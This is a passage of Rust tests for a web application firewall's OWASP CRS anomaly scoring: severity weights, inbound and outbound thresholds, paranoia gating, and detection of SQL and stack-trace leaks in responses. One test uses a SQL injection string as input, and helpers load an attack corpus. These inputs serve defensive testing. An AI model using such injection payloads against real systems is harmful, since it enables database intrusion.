        assert_eq!(Severity::parse("Error"), Some(Severity::Error));
        assert_eq!(Severity::parse("warning"), Some(Severity::Warning));
        assert_eq!(Severity::parse("notice"), Some(Severity::Notice));
        // The converter's earlier response-phase vocabulary, kept readable
        // rather than silently defaulted: upstream 953100 is `severity:'ERROR'`.
        assert_eq!(Severity::parse("high"), Some(Severity::Error));
        assert_eq!(Severity::parse("nonsense"), None);
    }

    /// The point that decides whether this change is safe: a single `critical`
    /// rule scores 5 against a threshold of 5, so it still blocks alone.
    #[test]
    fn one_critical_rule_still_blocks_on_its_own() {
        let checker = OWASPCheck::from_yaml(&scored_rules_yaml(&["critical"]));
        let hit = checker.check(&scoring_ctx("x=p0")).expect("critical must block alone");
        assert_eq!(hit.rule_id.as_deref(), Some("TEST-0"));
        assert!(hit.detail.contains("score 5 reached the threshold 5"), "{}", hit.detail);
    }

    /// …and the mirror image: a single `warning` rule is 3 of the 5 needed, so
    /// it no longer blocks — which is exactly what upstream does with it.
    #[test]
    fn one_warning_rule_scores_but_does_not_block() {
        let checker = OWASPCheck::from_yaml(&scored_rules_yaml(&["warning"]));
        assert!(checker.check(&scoring_ctx("x=p0")).is_none());
    }

    /// A single `error` rule is 4 of 5 — also short on its own.
    #[test]
    fn one_error_rule_scores_but_does_not_block() {
        let checker = OWASPCheck::from_yaml(&scored_rules_yaml(&["error"]));
        assert!(checker.check(&scoring_ctx("x=p0")).is_none());
    }

    /// Two sub-threshold rules corroborate each other and cross the line. This
    /// is the case the old first-match-wins engine could not express at all in
    /// one direction and over-expressed in the other.
    #[test]
    fn two_warning_rules_accumulate_past_the_threshold() {
        let checker = OWASPCheck::from_yaml(&scored_rules_yaml(&["warning", "warning"]));
        assert!(checker.check(&scoring_ctx("x=p0")).is_none(), "one warning is 3");
        let both = checker
            .check(&scoring_ctx("x=p0&y=p1"))
            .expect("3 + 3 must reach the threshold of 5");
        assert!(
            both.detail.contains("score 6 reached the threshold 5"),
            "{}",
            both.detail
        );
        assert!(both.detail.contains("TEST-0"), "{}", both.detail);
        assert!(both.detail.contains("TEST-1"), "{}", both.detail);
    }

    /// A notice (2) and a warning (3) also add up to exactly the threshold.
    #[test]
    fn a_notice_and_a_warning_reach_the_threshold_together() {
        let checker = OWASPCheck::from_yaml(&scored_rules_yaml(&["notice", "warning"]));
        assert!(checker.check(&scoring_ctx("x=p0")).is_none());
        assert!(checker.check(&scoring_ctx("x=p1")).is_none());
        assert!(checker.check(&scoring_ctx("x=p0&y=p1")).is_some());
    }

    /// The verdict names the heaviest contributor, and ties keep load order —
    /// the same precedence the pre-scoring check had.
    #[test]
    fn the_verdict_names_the_heaviest_contributor_and_ties_keep_load_order() {
        let checker = OWASPCheck::from_yaml(&scored_rules_yaml(&["warning", "critical"]));
        let hit = checker.check(&scoring_ctx("x=p0&y=p1")).expect("3 + 5 blocks");
        assert_eq!(hit.rule_id.as_deref(), Some("TEST-1"), "critical outweighs warning");

        let tied = OWASPCheck::from_yaml(&scored_rules_yaml(&["critical", "critical"]));
        let hit = tied.check(&scoring_ctx("x=p0&y=p1")).expect("5 + 5 blocks");
        assert_eq!(hit.rule_id.as_deref(), Some("TEST-0"), "a tie goes to the first rule");
    }

    /// `deny` is unconditional: it does not wait for a score, and it says so.
    #[test]
    fn a_deny_rule_blocks_regardless_of_the_score() {
        let yaml = "version: \"1.0\"\nrules:\n  - id: TEST-DENY\n    name: virtual patch\n    \
                    category: test\n    severity: notice\n    paranoia: 1\n    field: query\n    \
                    operator: contains\n    value: \"p0\"\n    action: deny\n";
        let checker = OWASPCheck::from_yaml(yaml);
        let hit = checker.check(&scoring_ctx("x=p0")).expect("deny must block alone");
        assert_eq!(hit.rule_id.as_deref(), Some("TEST-DENY"));
        assert!(hit.detail.contains("action=deny"), "{}", hit.detail);
    }

    /// `log` records the match and contributes nothing, so it can never block
    /// by itself or push another rule over the line.
    #[test]
    fn a_log_rule_contributes_no_score() {
        let yaml = "version: \"1.0\"\nrules:\n  - id: TEST-LOG\n    name: observation\n    \
                    category: test\n    severity: critical\n    paranoia: 1\n    field: query\n    \
                    operator: contains\n    value: \"p0\"\n    action: log\n";
        let checker = OWASPCheck::from_yaml(yaml);
        assert!(checker.check(&scoring_ctx("x=p0")).is_none());
    }

    /// The threshold is the operator's dial. Lowering it to 3 lets a lone
    /// warning block again; raising it to 6 stops a lone critical.
    #[test]
    fn the_threshold_is_configurable() {
        let permissive = OwaspConfig {
            inbound_anomaly_score_threshold: 6,
            ..OwaspConfig::default()
        };
        let checker = OWASPCheck::from_yaml(&scored_rules_yaml(&["critical"])).with_config(&permissive);
        assert!(checker.check(&scoring_ctx("x=p0")).is_none(), "5 < 6");

        let strict = OwaspConfig {
            inbound_anomaly_score_threshold: 3,
            ..OwaspConfig::default()
        };
        let checker = OWASPCheck::from_yaml(&scored_rules_yaml(&["warning"])).with_config(&strict);
        assert!(checker.check(&scoring_ctx("x=p0")).is_some(), "3 >= 3");
    }

    /// A threshold of 0 would be reached by a request that matched nothing.
    /// The config rejects it, and the runtime clamps it as a second line.
    #[test]
    fn a_zero_threshold_is_rejected_and_clamped() {
        let broken = OwaspConfig {
            inbound_anomaly_score_threshold: 0,
            ..OwaspConfig::default()
        };
        assert!(broken.validate().is_err());

        let checker = OWASPCheck::from_yaml(&scored_rules_yaml(&["critical"])).with_config(&broken);
        assert!(
            checker.check(&scoring_ctx("nothing=matches")).is_none(),
            "a clamped threshold must not turn an empty match set into a block"
        );
    }

    /// Turning scoring off restores the pre-scoring behaviour exactly: the
    /// first matching rule blocks whatever its severity.
    #[test]
    fn disabling_scoring_restores_first_match_wins() {
        let cfg = OwaspConfig {
            anomaly_scoring: false,
            ..OwaspConfig::default()
        };
        let checker = OWASPCheck::from_yaml(&scored_rules_yaml(&["notice"])).with_config(&cfg);
        let hit = checker
            .check(&scoring_ctx("x=p0"))
            .expect("first match wins when scoring is off");
        assert_eq!(hit.rule_id.as_deref(), Some("TEST-0"));
        assert!(hit.detail.contains("triggered"), "{}", hit.detail);
    }

    /// The paranoia gate applies to the *score*, not only to the match: an
    /// out-of-scope rule contributes nothing, so it cannot push an in-scope
    /// rule over the threshold.
    #[test]
    fn an_out_of_scope_rule_contributes_nothing() {
        let yaml = "version: \"1.0\"\nrules:\n  - id: TEST-PL1\n    name: pl1\n    category: test\n    \
                    severity: warning\n    paranoia: 1\n    field: query\n    operator: contains\n    \
                    value: \"p0\"\n    action: block\n  - id: TEST-PL2\n    name: pl2\n    \
                    category: test\n    severity: warning\n    paranoia: 2\n    field: query\n    \
                    operator: contains\n    value: \"p1\"\n    action: block\n";
        let checker = OWASPCheck::from_yaml(yaml);

        let at_paranoia = |level: u8| {
            let mut ctx = scoring_ctx("x=p0&y=p1");
            ctx.host_config = Arc::new(HostConfig {
                code: "test".into(),
                host: "example.com".into(),
                defense_config: DefenseConfig {
                    owasp_set: true,
                    owasp_paranoia: level,
                    ..DefenseConfig::default()
                },
                ..HostConfig::default()
            });
            ctx
        };

        assert!(
            checker.check(&at_paranoia(1)).is_none(),
            "at PL1 only the PL1 rule scores: 3 < 5"
        );
        assert!(
            checker.check(&at_paranoia(2)).is_some(),
            "at PL2 both score: 3 + 3 >= 5"
        );
    }

    /// An unreadable severity is scored `critical` (fail-closed) and the rule
    /// id is recorded, so a typo shows up as a diagnostic rather than as a
    /// quietly weakened rule.
    #[test]
    fn an_unknown_severity_is_scored_critical_and_recorded() {
        let checker = OWASPCheck::from_yaml(&scored_rules_yaml(&["definitely-not-a-severity"]));
        assert_eq!(checker.load_summary().severity_defaulted, vec!["TEST-0".to_owned()]);
        assert!(
            checker.check(&scoring_ctx("x=p0")).is_some(),
            "the fail-closed default must still block alone"
        );
    }

    /// The `detail` an operator reads has to account for the whole score, and
    /// say so explicitly when it stops naming rules.
    #[test]
    fn the_detail_accounts_for_every_contributing_rule() {
        let many = vec!["notice"; MAX_NAMED_CONTRIBUTORS + 3];
        let checker = OWASPCheck::from_yaml(&scored_rules_yaml(&many));
        let query = (0..many.len())
            .map(|i| format!("a{i}=p{i}"))
            .collect::<Vec<_>>()
            .join("&");
        let hit = checker.check(&scoring_ctx(&query)).expect("15 notices must block");

        let expected_score = 2 * many.len();
        assert!(
            hit.detail.contains(&format!("score {expected_score} reached")),
            "the score must be the full sum, not the truncated list: {}",
            hit.detail
        );
        assert!(
            hit.detail.contains(&format!("{} rule(s) contributed", many.len())),
            "{}",
            hit.detail
        );
        assert!(
            hit.detail.contains("and 3 more"),
            "elision must be explicit: {}",
            hit.detail
        );
    }

    /// The startup broadcast has to answer "what does it take to get blocked"
    /// and "which of my rules can do it alone" without opening the rule set.
    #[test]
    fn the_startup_broadcast_states_the_model_and_the_rules_that_block_alone() {
        let checker = OWASPCheck::from_yaml(&scored_rules_yaml(&["critical", "warning", "warning"]));
        let lines = checker.scoring_broadcast().join("\n");
        assert!(lines.contains("threshold"), "{lines}");
        assert!(lines.contains("critical=+5"), "{lines}");
        assert!(lines.contains("1 reach the threshold alone"), "{lines}");
        assert!(lines.contains("2 now need corroboration"), "{lines}");

        let off = OwaspConfig {
            anomaly_scoring: false,
            ..OwaspConfig::default()
        };
        let disabled = OWASPCheck::from_yaml(&scored_rules_yaml(&["warning"])).with_config(&off);
        assert!(
            disabled.scoring_broadcast().join("\n").contains("DISABLED"),
            "an operator must be told when the stricter mode is on"
        );
    }

    /// The shipped rule set, stated as the numbers the scoring model turns on.
    /// This is the inventory the change is judged against: it is *not* mostly
    /// low-severity rules, so scoring is not mostly a relaxation.
    #[test]
    fn the_shipped_rule_set_is_almost_entirely_critical() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        let mut counts: BTreeMap<&str, usize> = BTreeMap::new();
        for rule in &checker.rules {
            *counts.entry(rule.severity.label()).or_default() += 1;
        }
        let critical = counts.get("critical").copied().unwrap_or_default();
        let warning = counts.get("warning").copied().unwrap_or_default();
        let notice = counts.get("notice").copied().unwrap_or_default();

        assert_eq!(
            critical + warning + notice,
            checker.request_rule_count(),
            "the enforced request set is only critical, warning and notice rules: {counts:?}"
        );
        // 223 critical / 11 warning / 1 notice. The scoring model changes the
        // verdict of a lone match for the 12 low-severity rules only — 95% of
        // the enforced set still blocks on a single hit — so this is a
        // false-positive control, not a relaxation of detection. Pinned so a
        // rule-file change that shifts the balance has to be argued for in the
        // diff. 207 critical before the `multipart/form-data` parser: all nine
        // rules it turned on are `severity: CRITICAL` upstream, which is why
        // the ratio barely moves. 216 / 10 / 0 before `header:<name>`: of the
        // six 920 rules it turned on, four are CRITICAL (920275, 920520,
        // 920521, 920600), one WARNING (920210) and one is the first NOTICE in
        // the set (920310, an empty Accept header — upstream scores it 2, below
        // the inbound threshold, so it cannot block on its own by design). 220
        // critical before the content-type policy: its three rules are
        // CRITICAL upstream (920420, 920480, 920530).
        assert_eq!(warning, 11, "the rules that stop blocking alone: {counts:?}");
        assert_eq!(notice, 1, "CRS-920310, the only notice-severity rule: {counts:?}");
        assert_eq!(critical, 226, "the rules that still block alone: {counts:?}");

        // The response set has its own shape and its own threshold, so it is
        // counted separately. 43 critical + 16 error, all of which reach the
        // outbound threshold of 4 on their own — which is upstream's posture
        // for RESPONSE-95x, not a local escalation.
        let mut response_counts: BTreeMap<&str, usize> = BTreeMap::new();
        for rule in &checker.response_rules {
            *response_counts.entry(rule.severity.label()).or_default() += 1;
        }
        assert_eq!(
            response_counts.get("critical").copied().unwrap_or_default(),
            43,
            "{response_counts:?}"
        );
        assert_eq!(
            response_counts.get("error").copied().unwrap_or_default(),
            16,
            "{response_counts:?}"
        );
        assert_eq!(response_counts.values().sum::<usize>(), checker.response_rule_count());
        assert!(
            checker.load_summary().severity_defaulted.is_empty(),
            "every shipped rule must declare a severity this engine understands: {:?}",
            checker.load_summary().severity_defaulted
        );
        assert!(
            checker.load_summary().action_defaulted.is_empty(),
            "every shipped rule must declare an action this engine understands: {:?}",
            checker.load_summary().action_defaulted
        );
    }

    /// The converter has written `crs_id:` into every generated file since it
    /// was written, and until this field existed serde discarded all of it —
    /// leaving the engine unable to name a rule the way every other CRS tool
    /// names it.
    #[test]
    fn every_shipped_rule_carries_its_upstream_crs_id() {
        let checker = OWASPCheck::from_directory(&crs_dir());
        assert!(checker.rule_count() > 0, "no rules loaded from {}", crs_dir().display());
        let missing: Vec<&str> = checker
            .rules
            .iter()
            .filter(|r| r.crs_id.is_none())
            .map(|r| r.id.as_str())
            .collect();
        assert!(missing.is_empty(), "rules without an upstream CRS id: {missing:?}");
        let libinjection = checker
            .rules
            .iter()
            .find(|r| r.id == "CRS-942100")
            .expect("CRS-942100 is in the shipped rule set");
        assert_eq!(libinjection.crs_id, Some(942_100));
    }

    /// A rule file that predates the `crs_id:` key must still yield the numeric
    /// id, because the prefixed `id:` has always carried it.
    #[test]
    fn a_missing_crs_id_is_recovered_from_the_prefixed_id() {
        let checker = OWASPCheck::from_yaml(
            r"
version: '1.0'
rules:
  - id: CRS-931100
    name: Legacy rule without crs_id
    severity: critical
    paranoia: 1
    field: query
    operator: contains
    value: 'legacy'
    action: block
  - id: LOCAL-1
    name: Rule with no upstream counterpart
    severity: critical
    paranoia: 1
    field: query
    operator: contains
    value: 'local'
    action: block
",
        );
        assert_eq!(checker.rules.len(), 2);
        let by_id = |id: &str| {
            checker
                .rules
                .iter()
                .find(|r| r.id == id)
                .map(|r| r.crs_id)
                .expect("rule present in the inline rule set")
        };
        assert_eq!(by_id("CRS-931100"), Some(931_100));
        assert_eq!(by_id("LOCAL-1"), None);
    }

    // ── Response phase ────────────────────────────────────────────────────────

    /// A response context around `body`/`status`, with the request that
    /// provoked it carrying nothing a request-phase rule could match.
    fn response_ctx(status: u16, body: &str, paranoia: u8) -> ResponseCtx {
        let mut request = make_ctx("GET", "/report", 0);
        request.host_config = Arc::new(HostConfig {
            code: "test".into(),
            host: "example.com".into(),
            defense_config: DefenseConfig {
                owasp_set: true,
                owasp_paranoia: paranoia,
                ..DefenseConfig::default()
            },
            ..HostConfig::default()
        });
        ResponseCtx {
            request,
            status,
            headers: HashMap::from([("content-type".to_owned(), "text/html".to_owned())]),
            body_preview: Bytes::copy_from_slice(body.as_bytes()),
            body_truncated: false,
        }
    }

    fn crs_checker() -> OWASPCheck {
        OWASPCheck::from_directory(&crs_dir()).with_config(&OwaspConfig::default())
    }

    /// The wiring, end to end: an Oracle error in the body is a CRS-951120 hit,
    /// the outbound score reaches the outbound threshold, and the verdict names
    /// 959100 rather than the request-phase 949110.
    #[test]
    fn a_sql_error_in_the_response_body_is_caught_by_the_response_pipeline() {
        let checker = crs_checker();
        let ctx = response_ctx(200, "<html>ORA-00933: SQL command not properly ended</html>", 1);
        let hit = ResponseCheck::check(&checker, &ctx).expect("CRS-951120 must fire on an Oracle error");
        assert!(hit.detail.contains("CRS-959100"), "{}", hit.detail);
        assert!(hit.detail.contains("CRS-951120"), "{}", hit.detail);
        assert_eq!(hit.phase, Phase::Owasp);
    }

    /// The same body through the *request* pipeline must do nothing: a response
    /// rule that leaked into the request phase would fire on every bug report
    /// pasted into a form.
    #[test]
    fn a_response_rule_cannot_fire_on_a_request() {
        let checker = crs_checker();
        assert!(
            checker
                .check(&make_ctx_with_body("note=ORA-00933: SQL command not properly ended", 4))
                .is_none(),
            "an Oracle error in a REQUEST body is not a leak"
        );
    }

    /// A clean response scores nothing, and — the part that matters for a proxy
    /// — costs no verdict.
    #[test]
    fn an_ordinary_response_body_is_not_a_finding() {
        let checker = crs_checker();
        for body in [
            "<html><body><h1>Welcome</h1><p>All systems normal.</p></body></html>",
            "{\"status\":\"ok\",\"items\":[1,2,3]}",
            "<html>Index of the documentation is on the wiki</html>",
        ] {
            assert!(
                ResponseCheck::check(&checker, &response_ctx(200, body, 4)).is_none(),
                "false positive on an ordinary response: {body}"
            );
        }
    }

    /// `950100` (`RESPONSE_STATUS ^5\d{2}$`) is a paranoia-2 rule, so a 500 is
    /// clean at PL1 and a finding at PL2. This is also the only rule that reads
    /// the status, so it is what proves `Field::ResponseStatus` is wired.
    #[test]
    fn the_status_code_is_a_response_surface_gated_by_paranoia() {
        let checker = crs_checker();
        assert!(
            ResponseCheck::check(&checker, &response_ctx(500, "<html>oops</html>", 1)).is_none(),
            "950100 is paranoia 2; a 500 must be clean at PL1"
        );
        let hit = ResponseCheck::check(&checker, &response_ctx(500, "<html>oops</html>", 2))
            .expect("950100 must fire on a 5xx at PL2");
        assert!(hit.detail.contains("CRS-950100"), "{}", hit.detail);
        assert!(
            ResponseCheck::check(&checker, &response_ctx(200, "<html>oops</html>", 2)).is_none(),
            "a 200 is not a 5xx"
        );
    }

    /// The threshold difference, stated as a test because it is the single
    /// easiest thing to get wrong: the outbound comparison is against 4, and one
    /// `error` rule (weight 4) therefore acts alone where the same rule would
    /// not reach the inbound 5.
    #[test]
    fn one_error_response_rule_reaches_the_outbound_threshold_alone() {
        let cfg = OwaspConfig::default();
        assert_eq!(cfg.outbound_anomaly_score_threshold, 4, "upstream tx default");
        assert_eq!(cfg.inbound_anomaly_score_threshold, 5, "and it is NOT the inbound one");
        assert!(cfg.error_anomaly_score >= cfg.outbound_anomaly_score_threshold);
        assert!(cfg.error_anomaly_score < cfg.inbound_anomaly_score_threshold);

        // CRS-952110 (Java errors) is `severity: error`, i.e. exactly 4.
        let checker = crs_checker();
        let hit = ResponseCheck::check(
            &checker,
            &response_ctx(200, "<pre>java.lang.NullPointerException</pre>", 1),
        )
        .expect("a lone ERROR response rule must reach the outbound threshold");
        assert!(hit.detail.contains("score 4 reached the threshold 4"), "{}", hit.detail);
    }

    /// Raising the outbound threshold must actually raise it — the dial is wired
    /// to the response verdict and to nothing else.
    #[test]
    fn the_outbound_threshold_is_configurable_and_independent() {
        let strict_inbound = OwaspConfig {
            inbound_anomaly_score_threshold: 1,
            outbound_anomaly_score_threshold: 99,
            ..OwaspConfig::default()
        };
        let checker = OWASPCheck::from_directory(&crs_dir()).with_config(&strict_inbound);
        assert!(
            ResponseCheck::check(
                &checker,
                &response_ctx(200, "<pre>java.lang.NullPointerException</pre>", 1)
            )
            .is_none(),
            "an unreachable outbound threshold must suppress the response verdict"
        );
        // …while the inbound one, set to 1, still blocks the request phase.
        assert!(
            checker.check(&make_ctx_with_query("id=1' or '1'='1")).is_some(),
            "the inbound threshold must be unaffected by the outbound one"
        );
    }

    /// Two response rules on one body sum into one verdict rather than each
    /// producing its own — the accumulator, not first-match-wins.
    #[test]
    fn response_contributions_accumulate_into_one_verdict() {
        let checker = crs_checker();
        let ctx = response_ctx(
            200,
            "<html>ORA-00933: SQL command not properly ended<br>java.lang.NullPointerException</html>",
            1,
        );
        let hit = ResponseCheck::check(&checker, &ctx).expect("both rules fire");
        // 951120 critical (5) + 952110 error (4).
        assert!(hit.detail.contains("score 9 reached the threshold 4"), "{}", hit.detail);
        assert!(hit.detail.contains("2 rule(s) contributed"), "{}", hit.detail);
    }

    /// A host with CRS switched off must not be inspected, in either phase.
    #[test]
    fn a_host_with_owasp_off_is_not_inspected_in_the_response_phase() {
        let checker = crs_checker();
        let mut ctx = response_ctx(200, "<html>ORA-00933: SQL command not properly ended</html>", 4);
        ctx.request.host_config = Arc::new(HostConfig {
            defense_config: DefenseConfig {
                owasp_set: false,
                ..DefenseConfig::default()
            },
            ..HostConfig::default()
        });
        assert!(ResponseCheck::check(&checker, &ctx).is_none());
    }

    /// The startup broadcast has to name the outbound threshold: an operator who
    /// reads only "threshold 5" and assumes it governs responses has been misled.
    #[test]
    fn the_broadcast_states_both_thresholds() {
        let lines = crs_checker().scoring_broadcast().join("\n");
        assert!(lines.contains("inbound score reaches 5"), "{lines}");
        assert!(lines.contains("OUTBOUND score reaches 4"), "{lines}");
        assert!(lines.contains("959100"), "{lines}");
        assert!(lines.contains("59 enforced"), "{lines}");
    }

    /// With no response rule loaded the check must decline before it looks at
    /// anything, because that is what keeps the gateway's response path off.
    #[test]
    fn a_rule_set_without_response_rules_registers_nothing() {
        let checker = OWASPCheck::from_yaml(&single_rule_yaml("query", "contains", "evil"));
        assert_eq!(checker.response_rule_count(), 0);
        assert!(ResponseCheck::check(&checker, &response_ctx(500, "ORA-00933:", 4)).is_none());
    }

    /// CRS-954130 is the rule the `!@op` gap cost most visibly: a `phase:4`
    /// rule both of whose conditions this engine can read, which used to be
    /// emitted as `operator: regex, value: '!@rx ^404$'` — a pattern matching
    /// the literal text `!@rx ^404$`, so it could never fire — and was then
    /// dropped outright.
    ///
    /// Its negation carries the meaning: an ASP.NET stack trace on a 404 is the
    /// framework's own "not found" page and says nothing about the
    /// application, while the same text on any other status is the leak.
    #[test]
    fn the_negated_response_status_rule_distinguishes_404_from_a_leak() {
        let checker = crs_checker();
        let asp_error = "<h1>Server Error in '/shop' Application.</h1><pre>at Shop.Db.Open()</pre>";

        let leak = ResponseCheck::check(&checker, &response_ctx(500, asp_error, 1))
            .expect("an ASP.NET stack trace on a 500 is a leak");
        assert!(leak.detail.contains("954130"), "{}", leak.detail);

        assert!(
            ResponseCheck::check(&checker, &response_ctx(404, asp_error, 1)).is_none(),
            "the same text on a 404 is the framework's own not-found page"
        );
        assert!(
            ResponseCheck::check(&checker, &response_ctx(500, "<h1>Something went wrong</h1>", 1)).is_none(),
            "an ordinary error page is not a leak"
        );
    }

    /// A truncated body is reported as such: "no leak found" in a prefix is a
    /// weaker statement than "no leak", and the verdict text has to say so.
    #[test]
    fn a_truncated_body_says_so_in_the_verdict() {
        let checker = crs_checker();
        let mut ctx = response_ctx(200, "<html>ORA-00933: SQL command not properly ended</html>", 1);
        ctx.body_truncated = true;
        let hit = ResponseCheck::check(&checker, &ctx).expect("the finding is inside the inspected prefix");
        assert!(hit.detail.contains("body truncated"), "{}", hit.detail);
    }

    // ── B54: the CRS head memo ─────────────────────────────────────────────────

    thread_local! {
        /// Head-side value tests made on this thread ([`super::test_head_value`]).
        pub(super) static HEAD_VALUE_TESTS: Cell<u64> = const { Cell::new(0) };
    }

    /// Head-side value tests made on this thread so far.
    fn head_value_tests() -> u64 {
        HEAD_VALUE_TESTS.with(Cell::get)
    }

    /// The `tests/lane2/` corpus: committed request fixtures, attacks and
    /// benign traffic.
    const LANE2_CORPUS: [&str; 4] = [
        include_str!("../../../../tests/lane2/corpus/attack-core.jsonl"),
        include_str!("../../../../tests/lane2/corpus/attack-t2.jsonl"),
        include_str!("../../../../tests/lane2/corpus/benign-app.jsonl"),
        include_str!("../../../../tests/lane2/corpus/benign-content.jsonl"),
    ];

    /// One corpus row.
    struct CorpusRow {
        id: String,
        attack: bool,
        method: String,
        path: String,
        query: String,
        headers: HashMap<String, String>,
        content_type: Option<String>,
        body: Option<String>,
    }

    impl CorpusRow {
        /// The text the row carries its payload in: the body, else the decoded
        /// query, else the decoded path.
        fn payload(&self) -> String {
            if let Some(body) = &self.body {
                return body.clone();
            }
            let raw = if self.query.is_empty() { &self.path } else { &self.query };
            percent_decode(raw, Plus::IsSpace).into_owned()
        }
    }

    fn lane2_rows() -> Vec<CorpusRow> {
        LANE2_CORPUS
            .iter()
            .flat_map(|text| text.lines())
            .filter(|line| !line.trim().is_empty())
            .map(|line| {
                let row: serde_json::Value = serde_json::from_str(line).expect("a corpus row is JSON");
                let text = |key: &str| row.get(key).and_then(serde_json::Value::as_str).map(str::to_owned);
                let headers = row
                    .get("headers")
                    .and_then(serde_json::Value::as_object)
                    .map(|map| {
                        map.iter()
                            .filter_map(|(name, value)| {
                                value.as_str().map(|v| (name.to_ascii_lowercase(), v.to_owned()))
                            })
                            .collect()
                    })
                    .unwrap_or_default();
                CorpusRow {
                    id: text("id").unwrap_or_default(),
                    attack: text("label").as_deref() == Some("attack"),
                    method: text("method").unwrap_or_else(|| "GET".to_owned()),
                    path: text("path").unwrap_or_else(|| "/".to_owned()),
                    query: text("query").unwrap_or_default(),
                    headers,
                    content_type: text("content_type"),
                    body: text("body"),
                }
            })
            .collect()
    }

    /// Benign prose, the body of a corpus row that carries none, so its head
    /// meets several body windows.
    const FILLER_BODY: &str = "Minutes of the planning meeting. The team reviewed the quarterly \
        roadmap, agreed the release checklist and assigned the follow-up items. The next review \
        is scheduled once the beta feedback has been collected and summarised for everyone. ";

    fn with_paranoia(ctx: &mut RequestCtx, paranoia: u8) {
        let mut host = HostConfig::clone(&ctx.host_config);
        host.defense_config.owasp_paranoia = paranoia;
        ctx.host_config = Arc::new(host);
    }

    fn set_body(ctx: &mut RequestCtx, content_type: Option<&str>, body: &str) {
        if let Some(content_type) = content_type {
            ctx.headers.insert("content-type".to_owned(), content_type.to_owned());
        }
        ctx.headers.insert("content-length".to_owned(), body.len().to_string());
        ctx.content_length = body.len() as u64;
        ctx.body_preview = Bytes::copy_from_slice(body.as_bytes());
    }

    /// The request a corpus row describes, its body being the filler, three
    /// times over, when it has none.
    fn row_ctx(row: &CorpusRow, paranoia: u8) -> RequestCtx {
        let mut ctx = make_ctx(&row.method, &row.path, 0);
        ctx.req_id.clone_from(&row.id);
        ctx.query.clone_from(&row.query);
        ctx.headers.clone_from(&row.headers);
        ctx.headers
            .entry("host".to_owned())
            .or_insert_with(|| "example.com".to_owned());
        match &row.body {
            Some(body) => set_body(&mut ctx, row.content_type.as_deref(), body),
            None => set_body(&mut ctx, Some("text/plain"), &FILLER_BODY.repeat(3)),
        }
        with_paranoia(&mut ctx, paranoia);
        ctx
    }

    fn pct(text: &str) -> String {
        text.bytes().fold(String::new(), |mut out, b| {
            if b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-' | b'_' | b'~') {
                out.push(char::from(b));
            } else {
                let _ = write!(out, "%{b:02X}");
            }
            out
        })
    }

    /// `payload` as a body of one of the five kinds the body processors tell
    /// apart: its content type and its text.
    fn body_of(kind: usize, payload: &str) -> (&'static str, String) {
        let json = serde_json::to_string(payload).expect("a string serialises");
        let escaped = payload
            .replace('&', "&amp;")
            .replace('<', "&lt;")
            .replace('>', "&gt;")
            .replace('"', "&quot;");
        match kind % 5 {
            0 => (
                "application/json",
                format!("{{\"note\":{json},\"items\":[{{\"name\":\"a\",\"note\":{json}}}]}}"),
            ),
            1 => (
                "application/xml",
                format!("<?xml version=\"1.0\"?><doc><note lang=\"{escaped}\">{escaped}</note></doc>"),
            ),
            2 => (
                "application/x-www-form-urlencoded",
                format!("note={}&page=2", pct(payload)),
            ),
            3 => (
                "multipart/form-data; boundary=b54-boundary",
                format!(
                    "--b54-boundary\r\nContent-Disposition: form-data; name=\"note\"\r\n\r\n{payload}\r\n\
                     --b54-boundary\r\nContent-Disposition: form-data; name=\"upload\"; filename=\"{}\"\r\n\
                     Content-Type: text/plain\r\n\r\nplain file text\r\n--b54-boundary--\r\n",
                    payload.replace(['"', '\r', '\n'], "_")
                ),
            ),
            _ => ("text/plain", payload.to_owned()),
        }
    }

    /// `head` in every head surface the CRS reads — a query argument, a
    /// cookie, a non-curated header, `Referer` and `User-Agent` — with
    /// `body` as a body of `kind`.
    fn spread_ctx(id: &str, head: &str, kind: usize, body: &str, paranoia: u8) -> RequestCtx {
        let mut ctx = make_ctx("POST", "/api/notes", 0);
        ctx.req_id = id.to_owned();
        ctx.query = format!("q={}&page=1", pct(head));
        let line = head.replace(['\r', '\n'], " ");
        for (name, value) in [
            ("host", "example.com".to_owned()),
            ("cookie", format!("session=abc123; note={}", line.replace(';', ","))),
            ("x-note", line.clone()),
            ("referer", format!("https://example.com/search?q={}", pct(head))),
            ("user-agent", format!("Mozilla/5.0 {line}")),
        ] {
            ctx.headers.insert(name.to_owned(), value);
        }
        let (content_type, text) = body_of(kind, body);
        set_body(&mut ctx, Some(content_type), &text);
        with_paranoia(&mut ctx, paranoia);
        ctx
    }

    /// Words for generated prose, ASCII and not.
    const PROSE_WORDS: [&str; 16] = [
        "the",
        "quarterly",
        "report",
        "Grüße",
        "München",
        "café",
        "日本語",
        "テキスト",
        "Привет",
        "κόσμε",
        "señor",
        "über",
        "straße",
        "résumé",
        "team",
        "review",
    ];

    /// `len` bytes of prose, Unicode words included when `unicode`.
    fn prose(seed: &mut u64, len: usize, unicode: bool) -> String {
        let mut out = String::with_capacity(len + 16);
        while out.len() < len {
            *seed ^= *seed << 13;
            *seed ^= *seed >> 7;
            *seed ^= *seed << 17;
            let pick = usize::try_from(*seed % 16).unwrap_or(0);
            let word = PROSE_WORDS.get(pick).copied().unwrap_or("the");
            out.push_str(if unicode || word.is_ascii() { word } else { "team" });
            out.push(' ');
        }
        out
    }

    /// A request with a large head of prose — query, cookie, `User-Agent`,
    /// `Referer` and six other headers — and a prose body of `kind`.
    fn prose_ctx(seed: &mut u64, kind: usize, unicode: bool, paranoia: u8) -> RequestCtx {
        let mut ctx = spread_ctx("prose", "", kind, &prose(seed, 600, unicode), paranoia);
        ctx.query = format!("q={}", pct(&prose(seed, 2048, unicode)));
        ctx.headers.insert(
            "cookie".to_owned(),
            format!("a={}", prose(seed, 2048, unicode).replace(';', ",")),
        );
        ctx.headers.insert("user-agent".to_owned(), prose(seed, 1024, unicode));
        ctx.headers.insert("referer".to_owned(), prose(seed, 1024, unicode));
        for index in 0..6 {
            ctx.headers.insert(format!("x-pad-{index}"), prose(seed, 1024, unicode));
        }
        ctx
    }

    /// The test corpus of T1: every `tests/lane2/` row as it is; every attack
    /// payload spread over the head surfaces with the next attack payload as
    /// a body of each kind in turn; and large prose heads over each body kind.
    fn split_corpus(paranoia: u8) -> Vec<RequestCtx> {
        let rows = lane2_rows();
        let mut requests: Vec<RequestCtx> = rows.iter().map(|row| row_ctx(row, paranoia)).collect();
        let attacks: Vec<&CorpusRow> = rows.iter().filter(|row| row.attack).collect();
        for (index, row) in attacks.iter().enumerate() {
            let next = attacks
                .get((index + 1) % attacks.len())
                .map_or_else(String::new, |r| r.payload());
